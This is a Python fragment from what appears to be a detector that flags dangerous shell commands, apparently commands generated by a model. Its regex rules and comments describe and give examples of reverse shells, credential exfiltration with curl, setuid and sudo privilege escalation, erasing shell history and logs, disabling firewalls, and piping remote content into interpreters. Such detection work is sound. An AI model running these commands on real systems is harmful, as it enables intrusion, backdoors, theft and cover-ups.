    # Flushing every chain drops the rules that were permitting your own SSH
    # session. On a remote host with a default DROP policy this is a permanent
    # lockout needing console access to undo, so it is worth refusing to
    # auto-run even though a local reset is legitimate.
    (re.compile(r"\b(?i:iptables)\b[^|;]*\s-[FX]\b"
                r"|\b(?i:nft)\s+flush\s+ruleset\b"),
     "flushes firewall rules -- can lock you out of a remote machine"),
    # A truncating redirect (`>`, not `>>`) or a tee without -a over
    # authorized_keys removes the key you are currently logged in with.
    # ~/.ssh/authorized_keys never resolves through CRITICAL_FILES because it
    # is under `~`, so no path check reached it.
    (re.compile(r"(?<!>)>\s*[^\s|;>]*authorized_keys"
                r"|\btee\b(?!\s+-\w*a)[^|;]*authorized_keys"),
     "overwrites authorized_keys -- can lock you out of ssh"),
    # Anything group- or world-readable on a private key exposes it, and ssh
    # then refuses the key anyway. Matches a mode whose GROUP or OTHER digit is
    # >= 4, so the correct `chmod 600 ~/.ssh/id_rsa` stays silent.
    (re.compile(r"\bchmod\b[^|;]*\s(?:0?[0-7][4-7][0-7]|0?[0-7][0-7][4-7]|[ugoa]*\+r)\s"
                r"[^|;]*(?:id_rsa|id_dsa|id_ecdsa|id_ed25519|private[_-]?key|\.pem)\b"),
     "makes a private key readable by others -- exposes it, and ssh will reject it"),
    # Removing the package manager or libc leaves a machine that cannot install
    # its way back out. The trailing lookahead keeps `apt remove libc6-dev`
    # (an ordinary build-dep cleanup) from matching `libc6`.
    (re.compile(r"\b(?:apt|apt-get|aptitude|dpkg|yum|dnf|rpm)\b[^|;]*"
                r"\b(?:remove|purge|erase|autoremove)\b[^|;]*"
                r"(?<![\w-])(?:dpkg|apt|apt-get|coreutils|bash|libc6|glibc|systemd|"
                r"util-linux|sudo|linux-image)(?![\w-])"),
     "removes an essential package -- the system cannot recover on its own"),
    # Expiring the reflog and pruning is the one git operation with no undo:
    # it discards the recovery path that makes reset/rebase survivable.
    (re.compile(r"\bgit\s+reflog\s+expire\b[^|;]*--expire(?:=|\s+)(?:now|all)"
                r"|\bgit\s+gc\b[^|;]*--prune(?:=|\s+)now"),
     "expires the reflog -- removes git's last-resort recovery path"),

    # --- SEMANTIC CLASS: credential exfiltration -------------------------
    # A secret path on its own is not a finding (`chmod 600 ~/.ssh/id_rsa` is
    # the CORRECT thing to do) and a network sink on its own is not either
    # (`curl -d @payload.json`). The pair is. Both orders are matched because
    # the secret is the argument of the sink about as often as it is the source
    # of the pipe: `cat ~/.ssh/id_rsa | curl -d @- host` vs
    # `curl -F key=@~/.ssh/id_rsa host`.
    (re.compile(rf"(?:{SECRET_FILE})[^;&]{{0,240}}(?:{NET_SINK})"
                rf"|(?:{NET_SINK})[^;&]{{0,240}}(?:{SECRET_FILE})"
                rf"|{COPY_OUT}"),
     "sends a private key or credential file off this machine"),

    # --- SEMANTIC CLASS: reverse shells and callbacks --------------------
    # bash's /dev/tcp is not a real device: the shell itself opens the socket,
    # so no external binary appears in the command and nothing above this line
    # sees anything at all. Paired with a shell name or the `0>&1` stdin
    # re-attach, it is the canonical reverse shell and has essentially no
    # benign form. A bare `/dev/tcp` read (a port check) is left to CAUTION.
    (re.compile(r"\b(?:ba|z|k|da|a)?sh\b[^|;]{0,80}/dev/(?:tcp|udp)/"
                r"|/dev/(?:tcp|udp)/[^\s;]{0,80}0>&1"
                r"|>&\s{0,4}/dev/(?:tcp|udp)/"),
     "reverse shell: attaches a shell's stdin/stdout to a remote socket"),
    # netcat's -e/--exec hands an interpreter to whoever connects. Matched as
    # a flag CLUSTER ending in e or c so `-e` and `-ve` both hit, while the
    # everyday `nc -zv host 22` / `nc -l -p 4444` clusters (ending z, v, p)
    # do not.
    (re.compile(r"\b(?:nc|ncat|netcat|nc\.traditional)\b[^|;]{0,160}"
                r"(?:\s-\w{0,3}[ec](?=\s)|--exec\b|--sh-exec\b|--lua-exec\b)"),
     "netcat -e/--exec hands a shell to whoever connects"),
    # The no-`-e` workaround, for the many builds of netcat compiled without
    # it: a named pipe loops the shell's output back into the same connection.
    # `[^\n]` rather than `[^;]` here and in the interpreter rule below: the
    # whole point of this idiom is that it is a `;`-joined sequence, and the
    # scripted form embeds `;` inside the quoted program text.
    (re.compile(r"\bmkfifo\b[^\n]{0,200}\|[^\n]{0,200}\b(?:nc|ncat|netcat)\b"
                r"|\b(?:nc|ncat|netcat)\b[^\n]{0,200}\|[^\n]{0,200}\bmkfifo\b"),
     "named-pipe reverse shell (mkfifo looped into netcat)"),
    (re.compile(r"\bsocat\b[^;]{0,200}\b(?:EXEC|SYSTEM):"),
     "socat EXEC:/SYSTEM: runs a program for the remote peer -- a bind/reverse shell"),
    # The interpreter variants. `socket` alone is ordinary scripting, so a
    # shell-attach primitive (pty.spawn, dup2, an explicit /bin/sh) is required
    # alongside it -- `python3 -c 'import socket; print(socket.gethostname())'`
    # must stay silent.
    (re.compile(r"\b(?:python\d?(?:\.\d+)?|perl|ruby|php|node)\b[^\n]{0,400}\bsocket\b"
                r"[^\n]{0,400}(?:pty\.spawn|dup2|/bin/(?:ba|z|k|da)?sh|\bexec\s*\()"),
     "scripted reverse shell: opens a socket and attaches a shell to it"),

    # --- SEMANTIC CLASS: privilege escalation ----------------------------
    # A setuid binary runs as its OWNER for every user on the box, so
    # `chmod u+s /bin/bash` is a permanent root backdoor that leaves the
    # filesystem otherwise untouched. Only the setUID bit is DANGER here: the
    # setGID form (`g+s`, 2775) is the legitimate shared-directory idiom and is
    # a CAUTION below. The mode alternative needs four octal digits starting
    # 4/6/7, so the three-digit everyday modes (755, 644, 777) cannot match.
    (re.compile(r"\bchmod\b[^|;]{0,120}\s(?:0?[467][0-7]{3}|[ugoa]*u\+s|\+s(?=\s|$))"),
     "sets the setuid bit -- the file then runs as its owner (root) for every user"),
    # Group membership that is root by another name. The group must come AFTER
    # the verb, so a `sudo useradd bob` prefix does not match itself. `&` is
    # excluded from the span as well as `|;`: a real model output in the replay
    # set, `sudo useradd -m myuser && sudo passwd myuser && sudo usermod -aG
    # docker myuser`, matched `useradd` here and then the `sudo` of the NEXT
    # command as its group. The span must not cross a command boundary of any
    # kind, and `&&` is by far the commonest one in generated one-liners.
    (re.compile(r"\b(?:usermod|gpasswd|adduser|useradd)\b[^|;&]{0,120}"
                r"(?<![\w-])(?:sudo|wheel|admin|root)(?![\w-])"),
     "grants root-equivalent group membership"),
    # `NOPASSWD` has exactly one meaning wherever it appears, and
    # /etc/sudoers.d/ is a drop-in directory the /etc/sudoers rules never
    # covered because the filename differs every time.
    (re.compile(r"NOPASSWD"), "grants passwordless sudo"),
    (re.compile(r">\|?>?\s{0,4}/etc/sudoers\.d/|\btee\b[^|;]{0,120}/etc/sudoers"),
     "installs a new sudo rule"),
    # GTFOBins-style living off the land: sudo is granted for a specific tool,
    # and the tool is then made to spawn a shell, which inherits root. The tool
    # list alone is far too broad to act on (`sudo tar -czf ...` is routine),
    # so a shell-spawn primitive in the same segment is required. `-exec` with
    # one dash is deliberately NOT a primitive -- `sudo find /var/log -exec rm`
    # is ordinary and is judged by the delete rules instead.
    (re.compile(r"\bsudo\b[^|;&]{0,200}\b(?:find|tar|zip|awk|gawk|mawk|perl|python\d?|ruby"
                r"|node|lua|vim|vi|view|nano|ed|less|more|man|ftp|nmap|git|env|nice"
                r"|tcpdump|rsync|xargs)\b[^|;&]{0,200}"
                r"(?:/bin/(?:ba|z|k|da)?sh|\bsystem\s*\(|\bos\.system|pty\.spawn"
                r"|\bexec\s*\(|:!|!\s{0,2}/bin/|--interactive|checkpoint-action=exec)"),
     "living off the land: sudo runs a tool that then spawns a root shell"),

    # --- SEMANTIC CLASS: persistence -------------------------------------
    # A TRUNCATING redirect over a shell startup file replaces a config the
    # user has accumulated for years with one line. The append form is the
    # legitimate idiom and is a CAUTION below; `(?<!>)` is what separates them.
    (re.compile(rf"(?<!>)>\|?\s{{0,4}}\S{{0,64}}{SHELL_RC}(?![\w.])"),
     "overwrites a shell startup file, discarding everything already in it"),

    # --- SEMANTIC CLASS: history and log tampering -----------------------
    # Covering `history -c` but not `> ~/.bash_history` or `unset HISTFILE`
    # covered the announcement and not the act. All of these leave the machine
    # working perfectly and remove the record of what was done to it.
    (re.compile(r"(?<!>)>\|?\s{0,4}\S{0,64}\.(?:bash|zsh|sh)_history"
                r"|\b(?:rm|shred|truncate)\b[^|;]{0,120}\.(?:bash|zsh|sh)_history"
                r"|\bunset\s+HISTFILE(?![\w])|\bHISTFILE=(?:/dev/null|\s|$)"
                r"|\bset\s\+o\s+history\b|\bexport\s+HISTSIZE=0\b"),
     "erases or disables shell history -- hides what was run"),
    # Truncation and vacuuming only. Deleting a rotated log (`rm
    # /var/log/nginx/access.log.1`) and age-filtered rotation (`find /var/log
    # -mtime +7 -delete`, already downgraded above) are routine housekeeping;
    # zeroing a live log file or vacuuming the journal is not.
    (re.compile(r"(?<!>)>\|?\s{0,4}/var/log/\S+"
                r"|\btruncate\b[^|;]{0,80}-s\s{0,2}0\s+/var/log/"
                r"|\bjournalctl\b[^|;]{0,80}--vacuum-(?:time|size|files)"),
     "wipes a system log in place"),

    # --- SEMANTIC CLASS: firewall / MAC controls -------------------------
    # The branch's iptables -F rule covered flushing but not the other three
    # ways to reach the same state. A default DROP policy applied remotely, or
    # a firewall stopped on a host you reach over the network, needs console
    # access to undo -- the same lockout reasoning as the flush rule.
    (re.compile(r"\bufw\b[^|;&]{0,60}\b(?:disable|reset)\b|\bsetenforce\s+0\b"
                r"|\bsystemctl\b[^|;&]{0,60}\b(?:stop|disable|mask)\b[^|;&]{0,60}"
                r"\b(?:firewalld|ufw|iptables|nftables|apparmor)\b"
                r"|\biptables\b[^|;&]{0,80}-P\s+(?:INPUT|FORWARD)\s+DROP\b"),
     "disables the host firewall or its mandatory access control"),

    # --- SEMANTIC CLASS: storage teardown --------------------------------
    # The block-device rules above all key on a `/dev/sd*`-shaped path. LVM,
    # ZFS and md address their storage by NAME (`vg0/data`, `tank/home`), so
    # none of those rules could ever see them, and every verb here is as final
    # as mkfs. `umount /` and `umount -a` unmount the running root filesystem.
    (re.compile(r"\b(?:lvremove|vgremove|pvremove)\b|\bzpool\s+destroy\b|\bzfs\s+destroy\b"
                r"|\bmdadm\b[^|;]{0,80}--zero-superblock\b"
                r"|\bhdparm\b[^|;]{0,80}--security-erase"),
     "destroys a logical volume, pool or array"),
    (re.compile(r"\bumount\b[^|;]{0,40}(?:-\w{0,3}a(?=\s|$)|(?<!\S)/(?!\S))"),
     "unmounts the root filesystem (or everything)"),

    # --- SEMANTIC CLASS: remote code execution, beyond curl|sh -----------
    # The existing rule matched only a POSIX shell on the right of the pipe.
    # `curl ... | python3 -` and `curl ... | perl` execute attacker-chosen code
    # exactly as completely.
    (re.compile(r"\b(?:curl|wget)\b[^|;]{0,200}\|\s{0,4}(?:sudo\s+)?"
                r"(?:python\d?(?:\.\d+)?|perl|ruby|node|php)(?![\w.-])"),
     "pipes remote content straight into an interpreter"),
    # Process substitution and eval reach the same place without ever forming
    # a pipe, which is why the pipe-shaped rule above cannot see them.
    (re.compile(r"(?:\b(?:ba|z|k|da)?sh\b|\bsource\b|(?<![\w.])\.\s)[^|;]{0,40}"
                r"<\(\s{0,4}(?:curl|wget)\b"
                r"|\beval\b[^|;]{0,60}[\"']?\$\(\s{0,4}(?:curl|wget)\b"),
     "executes remote content via process substitution -- the same as curl | sh"),
    (re.compile(r"\bbase64\b[^|;]{0,60}(?:-d|--decode)[^|;]{0,60}"
                r"\|\s{0,4}(?:sudo\s+)?(?:ba|z|k|da)?sh\b"),
     "decodes and executes obfuscated content"),
]

WHOLE_CAUTION = [
    # --delete is destructive only with respect to its destination. Treating
    # every `rsync -a --delete ./src/ ./backup/` as DANGER flags ordinary
    # incremental backups; the critical-target case is caught per-segment below.
    (re.compile(r"\brsync\b[^|;]*--delete\b"),
     "rsync --delete removes files at the destination that are not in the source"),
    (re.compile(r"\b(awk|cut|sed)\b[^|]*\|\s*xargs\b[^|]*\b(kill|docker\s+rm|rm)\b"),
     "kills/removes using a field parsed from text -- verify the column is really an ID"),
    # Killing by a target the model CHOSE rather than one the user named. An
    # everyday-usage audit found "restart a hung process called worker.py"
    # produce `fuser -k 5000` -- a port never mentioned in the request, which
    # would terminate whatever unrelated service happens to hold it. The
    # existing "parsed field" rule did not fire, because the value is not
    # parsed from output at all: it is invented. A literal port or pid handed
    # to a kill verb is worth naming for exactly that reason.
    (re.compile(r"\b(?:fuser|pkill|killall|kill)\b(?:\s+-{1,2}\w+)*\s+-?\d+\s*(?:$|[|;&])"),
     "kills a process selected by a literal port or pid -- confirm it is the right one"),
    (re.compile(r"^\s*(sudo\s+)?ping\b(?![^|;]*\s-[a-zA-Z]*c\b)(?![^|;]*\s-c\d)"),
     "ping without -c runs until you interrupt it"),
    (re.compile(r"\b(curl|wget)\b[^|;]*\b(https?://|[a-z0-9-]+\.[a-z]{2,})"),
     "contacts the network"),
    (re.compile(r"\bdocker\s+system\s+prune\b[^|;]*-a|\bdocker\s+system\s+prune\s+-a"),
     "removes all unused docker images, not just dangling ones"),
    (re.compile(r"\bsudo\b"), "requires sudo"),
    (re.compile(r"\bsetfacl\b[^|;]*-\w*R\w*[^|;]*(?<!\S)"
                r"(/|/etc|/usr|/var|/home|/boot|/bin|/sbin|/root)(?!\S)"),
     "recursively rewrites ACLs on a critical path"),

    # --- SEMANTIC CLASSES, at CAUTION -----------------------------------
    # Everything here is legitimate often enough that DANGER would be noise,
    # but is worth naming because the user cannot see the consequence in the
    # command itself.

    # Reading a credential to the terminal is not exfiltration -- it is how you
    # check a key, and `sudo cat /etc/shadow` is how you check a lock state.
    # But it puts the secret into scrollback, the terminal's history, and any
    # session recording, so it deserves a word. The write verbs are excluded:
    # `ssh-keygen -f ~/.ssh/id_rsa` and `chmod 600 ~/.ssh/id_rsa` are the
    # correct handling of a key and must stay silent.
    (re.compile(rf"\b(?:cat|less|more|head|tail|strings|xxd|od|base64)\b"
                rf"[^|;]{{0,200}}(?:{SECRET_FILE})"),
     "prints a private key or credential file to the terminal"),
    # A raw socket opened by the shell with no shell attached to it: usually a
    # port check (`cat < /dev/tcp/host/22`), occasionally the first half of
    # something else. The reverse-shell shapes are DANGER above.
    (re.compile(r"/dev/(?:tcp|udp)/"),
     "opens a raw network socket through bash's /dev/tcp"),
    # `crontab -` REPLACES the crontab rather than adding to it, which is why
    # the persistence idiom is always `(crontab -l; echo ...) | crontab -`:
    # without the `crontab -l` the existing jobs are silently gone.
    (re.compile(r"\|\s{0,4}(?:sudo\s+)?crontab\s+-\s{0,4}(?:$|[|;&])"),
     "`crontab -` replaces the ENTIRE crontab with what it reads"),
    # Appending to a startup file or dropping a unit/cron file in place is the
    # normal way to install something, and also the normal way to install
    # something unwanted. The distinguishing fact the user needs is only that
    # it will run again by itself.
    (re.compile(rf">>\s{{0,4}}\S{{0,64}}{SHELL_RC}(?![\w.])"
                rf"|\btee\b[^|;]{{0,120}}{SHELL_RC}(?![\w.])"
                rf"|(?:>\|?>?|\btee\b[^|;]{{0,120}})\s{{0,4}}"
                rf"/etc/(?:cron\.[a-z]{{1,8}}/|crontab|rc\.local|systemd/system/|init\.d/)"),
     "installs code that will run automatically on every login or boot"),
    # World-writable means every account on the machine can rewrite the file,
    # including a compromised service account -- and for a directory it means
    # anyone can replace its contents. The mode alternative matches only modes
    # whose OTHER digit carries the write bit (2/3/6/7), so `755`, `644` and
    # `775` stay silent; `chmod -R 777 .` is the shape this exists for.
    (re.compile(r"\bchmod\b[^|;]{0,120}\s(?:[0-7]{0,1}[0-7]{2}[2367](?=\s|$)|[ugoa]*o\+w)"),
     "makes files writable by every user on the machine"),
    # setgid on a directory makes new files inherit its group, which is the
    # standard shared-project setup -- named, not warned about.
    (re.compile(r"\bchmod\b[^|;]{0,120}\s(?:0?[2][0-7]{3}(?=\s|$)|[ugoa]*g\+s)"),
     "sets the setgid bit"),
    # Remounting the root filesystem read-only does not destroy anything and is
    # undone by a remount, but every running service that writes will start
    # failing immediately.
    (re.compile(r"\bmount\b[^|;]{0,80}\bremount\b[^|;]{0,40}(?<!\S)/(?!\S)"),
     "remounts the root filesystem -- running services may start failing"),
]

PLACEHOLDER_RE = re.compile(r"<[^<>\s][^<>]*>")
PLACEHOLDER_HINT = re.compile(
    r"(/path/to/|/path/of/|\byour[-_]|\bmy[-_]|\bfilename\b|\bscript_name\b|"
    r"\bcontainer[-_]id\b|example\.com|username/repo)")


def _split_top_level(command: str) -> list[tuple[str, str | None]]:
    """Return quote-aware ``(clause, following operator)`` pairs."""
    # ANSI-C strings use single-quote delimiters but, unlike POSIX single
    # quotes, allow `\'`.  Decode and safely re-quote them first so an escaped
    # quote cannot make a later separator appear top-level.
    command = _decode_ansi_c(command)
    parts: list[tuple[str, str | None]] = []
    current: list[str] = []
    quote: str | None = None
    escaped = False
    i = 0

    while i < len(command):
        ch = command[i]

        if escaped:
            current.append(ch)
            escaped = False
            i += 1
            continue
        if ch == "\\" and quote != "'":
            current.append(ch)
            escaped = True
            i += 1
            continue
        if quote:
            current.append(ch)
            if ch == quote:
                quote = None
            i += 1
            continue
        if ch in ("'", '"'):
            quote = ch
            current.append(ch)
            i += 1
            continue

        # `>|` is one force-clobber redirect token, not a redirect followed by
        # a pipeline. Keep its pipe with the current clause. The same applies
        # to `>&`, `<&`, and `&>`: the `&` belongs to the redirection operator,
        # not to a background/AND-list separator.
        if ch == "|" and current and current[-1] == ">":
            current.append(ch)
            i += 1
            continue
        if ch == "&" and current and current[-1] in "><":
            current.append(ch)
            i += 1
            continue
        if ch == "&" and i + 1 < len(command) and command[i + 1] == ">":
            current.append(ch)
            i += 1
            continue
        if ch in "|;&\n":
            operator = ch
            if i + 1 < len(command) and command[i + 1] == ch and ch in "&|":
                operator += ch
                i += 1
            clause = "".join(current).strip()
            if clause:
                parts.append((clause, operator))
            current = []
            i += 1
            continue

        current.append(ch)
        i += 1

    clause = "".join(current).strip()
    if clause:
        parts.append((clause, None))
    return parts


def split_segments(command: str) -> list[str]:
    """Split on top-level shell operators so each clause is judged on its own.

    A correct first clause followed by a destructive one is a real observed
    failure mode, so every segment is checked independently. Patterns that must
    SEE an operator belong in WHOLE_DANGER instead.

    Quotes are preserved so an operator inside ``bash -c '...'`` remains part
    of the command string that the recursive shell-runner check inspects.
    """
    return [clause for clause, _ in _split_top_level(command)]


def _pipelines(command: str) -> list[list[str]]:
    """Return top-level pipelines without confusing ``||`` or quoted pipes."""
    out: list[list[str]] = []
    pipeline: list[str] = []
    for clause, operator in _split_top_level(command):
        pipeline.append(clause)
        if operator != "|":
            if len(pipeline) > 1:
                out.append(pipeline)
            pipeline = []
    if len(pipeline) > 1:
        out.append(pipeline)
    return out


# Filters that pass their input lines through unchanged, so a filename that
# left `find` with a space in it still has one when it reaches xargs.
_LINE_FILTERS = {"grep", "egrep", "fgrep", "sort", "uniq", "head", "tail"}

XARGS_SPLIT_WHY = ("find | xargs splits filenames on spaces -- a name like 'a -b.txt' "
                   "turns into an option (use find -print0 | xargs -0)")


def _xargs_splits_on_whitespace(tokens: list[str]) -> bool:
    """Is this clause an xargs that word-splits what it reads?

    xargs cuts its input on blanks and newlines unless told otherwise, so one
    filename with a space becomes two arguments. `-0`/`--null` and
    `-d`/`--delimiter` change the separator, and `-I`/`-i`/`--replace` switch
    it to one argument per line; any of them keeps a spaced name whole. BSD
    `-J` only moves where the arguments go, so it does not.
    """
    # xargs is itself a wrapper, so keep it while stripping the ones in front
    # (`sudo xargs`, and `env -S 'xargs ls'`, where it is inside a string).
    toks = _strip_command_prefixes(tokens, keep=frozenset({"xargs"}))
    if not toks or _executable_name(toks[0]) != "xargs":
        return False
    value_opts = WRAPPER_VALUE_OPTS["xargs"]
    optional_value_opts = WRAPPER_OPTIONAL_VALUE_OPTS["xargs"]
    # -I, -L and -n conflict and the last one given wins, so `-I {} -n2` is
    # back to splitting on blanks. GNU keeps -I in force for `-n 1` only.
    per_line = False
    i = 1
    while i < len(toks):
        opt = toks[i]
        if opt == "--" or not opt.startswith("-"):
            break
        following = toks[i + 1] if i + 1 < len(toks) else ""
        if opt.startswith("--"):
            name, attached, value = opt.partition("=")
            if name in ("--null", "--delimiter"):
                return False
            if name == "--replace":
                per_line = True
            elif name == "--max-lines":
                per_line = False
            elif name == "--max-args":
                per_line = per_line and (value if attached else following) == "1"
            if name in value_opts and not attached:
                i += 1
        else:
            # A short bundle: stop at the first letter that takes a value, so
            # the `0` of `-n10` or `-l10` is a count and not the -0 flag.
            bundle = opt[1:]
            for pos, letter in enumerate(bundle):
                short, rest = "-" + letter, bundle[pos + 1:]
                if letter == "0" or short == "-d":
                    return False
                if short in ("-I", "-i"):
                    per_line = True
                elif short in ("-L", "-l"):
                    per_line = False
                elif short == "-n":
                    per_line = per_line and (rest or following) == "1"
                if short in value_opts:
                    if not rest:
                        i += 1
                    break
                if short in optional_value_opts:
                    break
        i += 1
    return not per_line


# find predicates whose next token is an operand, not an action: the `-print0`
# in `find . -name '-print0'` is a filename pattern.
_FIND_OPERAND_PREDICATES = {
    "-name", "-iname", "-path", "-ipath", "-wholename", "-iwholename", "-regex",
    "-iregex", "-lname", "-ilname", "-newer", "-samefile", "-user", "-group",
    "-type", "-xtype", "-size", "-perm", "-fstype", "-mtime", "-mmin", "-atime",
    "-amin", "-ctime", "-cmin", "-used", "-uid", "-gid", "-inum", "-links",
    "-maxdepth", "-mindepth",
}


def _find_prints_plain_names(args: list[str]) -> bool:
    """Does this find write newline-separated filenames?

    -print0 is the NUL-separated form; -printf output is whatever the format
    says and need not be filenames at all.
    """
    i = 0
    while i < len(args):
        if args[i] in _FIND_OPERAND_PREDICATES:
            i += 2
            continue
        if args[i] in ("-print0", "-fprint0", "-printf", "-fprintf"):
            return False
        i += 1
    return True


def _find_feeds_splitting_xargs(pipeline: list[str]) -> bool:
    """`find ... | xargs cmd` with newline output and whitespace splitting.

    From issue #11: "list all files here upto depth 3 sorted by size" produced
    `find . -maxdepth 3 -type f | xargs ls -Ssh`, which died on a file called
    `workcomposer --no-sandbox.desktop` -- xargs split the name at the space
    and ls read the second half as an option. With `rm` on the right the same
    split deletes a file the user never selected.
    """
    raw = [_tokenize(clause) for clause in pipeline]
    for i, toks in enumerate(raw[:-1]):
        stripped = _strip_command_prefixes(toks)
        if not stripped or _executable_name(stripped[0]) != "find":
            continue
        if not _find_prints_plain_names(stripped[1:]):
            continue
        for later in raw[i + 1:]:
            if _xargs_splits_on_whitespace(later):
                return True
            head = _strip_command_prefixes(later)
            if not head or _executable_name(head[0]) not in _LINE_FILTERS:
                break
    return False


def _is_code_interpreter(verb: str) -> bool:
    """Recognize executable names that run source read from standard input.

    Package managers commonly install version-suffixed names (``perl5.34``,
    ``ruby3.2``, ``php8.3``), and macOS normally resolves executable paths
    case-insensitively.  Match those real executable families without accepting
    descriptive tools such as ``python-format`` or ``tclsh-helper``.
    """
    name = verb.casefold()
    if name in SHELL_RUNNERS:
        return True
    return bool(re.fullmatch(
        r"(?:python|pypy)(?:\d+(?:\.\d+)*m?)?"
        r"|(?:ruby|lua|tclsh|rscript)(?:\d+(?:\.\d+)*)?"
        r"|perl(?:\d+(?:\.\d+)*(?:-[a-z0-9_.+-]+)?)?"
        r"|php(?:-cgi)?(?:\d+(?:\.\d+)*)?"
        r"|node(?:js|\d+(?:\.\d+)*)?"
        r"|luajit(?:-?\d+(?:\.\d+)*(?:-[a-z0-9_.+-]+)?)?",
        name))


def _shell_command_string(verb: str, args: list[str]) -> str | None:
    """Return the string a supported shell will execute via `-c`, if any."""
    if verb in {"csh", "tcsh"}:
        # In csh/tcsh, -b and -n select the following word as a script file.
        # Treating every later `c` in a short-option bundle as `-c` therefore
        # produced false positives for `tcsh -b -c ...` and `tcsh -n -c ...`:
        # those commands try to open a file literally named "-c".  -D carries
        # an attached preprocessor definition whose value may also contain c.
        i = 0
        while i < len(args):
            arg = args[i]
            if arg == "--":
                return None
            if arg == "-c":
                return args[i + 1] if i + 1 < len(args) else None
            if arg.startswith("-") and not arg.startswith("--"):
                bundle = arg[1:]
                if bundle.startswith("D"):
                    i += 1
                    continue
                for option in bundle:
                    if option in {"b", "n"}:
                        return None
                    if option == "c":
                        return args[i + 1] if i + 1 < len(args) else None
                i += 1
                continue
            return None
        return None

    if verb == "fish":
        # fish uses getopt semantics: a required short-option argument may be
        # attached (`-Cecho`) or separate (`-C echo`).  Parse the bundle in
        # order so a `c` inside an attached value is never mistaken for -c.
        value_short = {"C", "d", "f", "D", "o", "p"}
        optional_short = {"I"}
        value_long = {opt for opt in SHELL_VALUE_OPTS["fish"] if opt.startswith("--")}
        optional_long = {"--install"}
        i = 0
        while i < len(args):
            arg = args[i]
            if arg == "--":
                return None
            if arg in {"--command", "-c"}:
                return args[i + 1] if i + 1 < len(args) else None
            if arg.startswith("--command="):
                return arg.split("=", 1)[1]
            if arg in value_long:
                i += 2
                continue
            if any(arg.startswith(opt + "=") for opt in value_long):
                i += 1
                continue
            if arg in optional_long:
                i += 1
                continue
            if any(arg.startswith(opt + "=") for opt in optional_long):
                i += 1
                continue
            if arg.startswith("-") and not arg.startswith("--"):
                bundle = arg[1:]
                consumed_next = False
                for pos, option in enumerate(bundle):
                    if option == "c":
                        attached = bundle[pos + 1:]
                        return attached or (args[i + 1] if i + 1 < len(args) else None)
                    if option in value_short:
                        consumed_next = not bool(bundle[pos + 1:])
                        break
                    if option in optional_short:
                        break
                i += 2 if consumed_next else 1
                continue
            return None
        return None

    value_opts = SHELL_VALUE_OPTS.get(verb, set())
    i = 0
    while i < len(args):
        arg = args[i]
        if arg == "--":
            return None
        if arg in {"-c", "--command"}:
            return args[i + 1] if i + 1 < len(args) else None
        if arg.startswith("--command="):
            return arg.split("=", 1)[1]
        if arg in value_opts:
            i += 2
            continue
        if any(arg.startswith(opt + "=") for opt in value_opts if opt.startswith("--")):
            i += 1
            continue
        if any(arg.startswith(opt) and arg != opt for opt in value_opts
               if len(opt) == 2 and opt[0] in "-+"):
            i += 1
            continue
        if arg.startswith("-") and not arg.startswith("--") and "c" in arg[1:]:
            return args[i + 1] if i + 1 < len(args) else None
        if arg.startswith(("-", "+")):
            i += 1
            continue
        return None
    return None


def _nested_commands(command: str) -> tuple[str, list[str]]:
    """Split off the bodies of `$(...)`, backticks, `<(...)` and `( ... )`.

    Returns the remaining text, with a NUL where each body was, and the bodies.
    Double quotes do not stop `$(...)` or backticks, so those count too.
    """
    command = _decode_ansi_c(command)
    bodies: list[str] = []
    outer: list[str] = []
    quote: str | None = None
    i, n, start = 0, len(command), 0
    while i < n:
        ch = command[i]
        if quote == "'":
            if ch == "'":
                quote = None
            i += 1
            continue
        if ch == "\\":
            i += 2
            continue
        if ch == "'" and quote is None:
            quote = "'"
        elif ch == '"':
            quote = None if quote else '"'
        elif ch == "`":
            end = command.find("`", i + 1)
            end = n if end < 0 else end
            bodies.append(command[i + 1:end])
            outer.append(command[start:i] + "\0")
            i, start = end, end + 1
        elif command[i:i + 2] == "((" and command[i - 1:i] == "$":
            i += 1                             # `$((...))` is arithmetic
        elif ch == "(" and (quote is None or command[i - 1:i] == "$"):
            depth, j, q = 1, i + 1, None
            while j < n and depth:
                c = command[j]
                if c == "\\":
                    j += 2
                    continue
                if q:
                    q = None if c == q else q
                elif c in "'\"":
                    q = c
                elif c == "(":
                    depth += 1
                elif c == ")":
                    depth -= 1
                j += 1
            bodies.append(command[i + 1:j - 1] if depth == 0 else command[i + 1:])
            outer.append(command[start:i] + "\0")
            i, start = j - 1, j
        i += 1
    return "".join(outer) + command[start:], bodies


def _check_nested(command: str, scoped: bool | None, depth: int) -> list[tuple[str, str]]:
    """check() each nested body in light of any `cd` before it.

    `scoped` is None before any cd, True after one into an ordinary directory,
    and False after one into a critical or unknown place.
    """
    findings: list[tuple[str, str]] = []
    outer, bodies = _nested_commands(command)
    remaining = iter(bodies)
    for clause, operator in _split_top_level(outer):
        for _ in range(clause.count("\0")):
            findings.extend(check(next(remaining), scoped, depth + 1))
        toks = _strip_command_prefixes(_tokenize(clause))
        # A cd in a pipeline or in the background runs in its own subshell.
        if not toks or _executable_name(toks[0]) != "cd" or operator in ("|", "&"):
            continue
        target = next((a for a in toks[1:] if not a.startswith("-")), "")
        if scoped is not False or target.startswith(("/", "~")):
            scoped = (bool(target.strip("./")) and "\0" not in target
                      and ".." not in target.split("/") and not _is_critical(target)[0])
    return findings


# shlex accumulates a token with `self.token = self.token + ch`, which is
# quadratic in the length of a SINGLE token. A remote endpoint is allowed to
# return up to engine._MAX_RESPONSE_BYTES, so one long unbroken line would sit
# in check() for hours. Measured: 200k chars 0.75s, 400k 2.3s, 800k 10.8s.
# No real command is anywhere near this, and truncating only ever hides
# findings from the tail -- a rule that matches the visible prefix still fires.
_MAX_COMMAND_CHARS = 4096
# `eval "$(eval "$(...` is checked twice per level, so depth has to stay small.
_MAX_NESTING = 8

# Filters that make a delete under a critical root routine, and the stricter set
# required for a delete under the current directory.
_FIND_NARROWING_RE = re.compile(
    r"-i?(?:name|path|regex)\b|-(?:mtime|mmin|atime|amin|ctime|cmin|size|newer)\b")
_FIND_NAME_FILTER_RE = re.compile(r"-i?(?:name|path|regex)\b")
# These start a new branch, which an earlier filter does not cover:
# `find ~ -name '*.tmp' -o -print0` prints everything that is NOT a .tmp file.
_FIND_OR_RE = re.compile(r"(?<!\S)(?:-o|-or|,)(?!\S)")


def _find_roots(args: list[str]) -> list[str]:
    """find's search roots: after its leading options, before the expression."""
    i = 0
    while i < len(args):
        a = args[i]
        if a in ("-H", "-L", "-P") or re.fullmatch(r"-O\d*", a):
            i += 1
        elif a == "-D":
            i += 2
        else:
            break
    roots = []
    for a in args[i:]:
        if a.startswith("-") or a in ("(", "!", "\\("):
            break
        roots.append(a)
    return roots


